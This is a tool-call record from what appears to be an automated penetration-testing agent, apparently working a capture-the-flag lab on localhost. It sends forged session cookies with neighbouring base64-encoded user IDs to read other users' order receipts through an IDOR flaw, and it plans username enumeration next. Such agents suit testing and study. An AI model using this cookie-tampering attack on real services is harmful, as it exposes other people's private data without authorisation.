# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 篡改session中user_id为相邻值验证跨用户IDOR读取receipt

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, 若全部返回755或相同内容则判定session绑定严格，转向其他用户名枚举","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"H":["Cookie: session=eyJ1c2VyX2lkIjoxMDAzMX0.test","Cookie: session=eyJ1c2VyX2lkIjoxMDAzM30.test","Cookie: session=eyJ1c2VyX2lkIjoxMDAzMH0.test","Cookie: session=eyJ1c2VyX2lkIjoxMDAzNH0.test"],"base-url":"http://127.0.0.1:32844","concurrent":5,"keyword":"flag","max-body-size":8192,"method":"GET","paths":"/order/300123/receipt\n/order/300214/receipt\n/order/300327/receipt\n/order/300481/receipt","redirect-times":0,"timeout":10},"human_readable_thought":"篡改session中user_id为相邻值验证跨用户IDOR读取receipt","identifier":"cross_user_idor_session_tamper","next_movements":[{"id":"cross_user_idor_test","op":"done"}]}
```

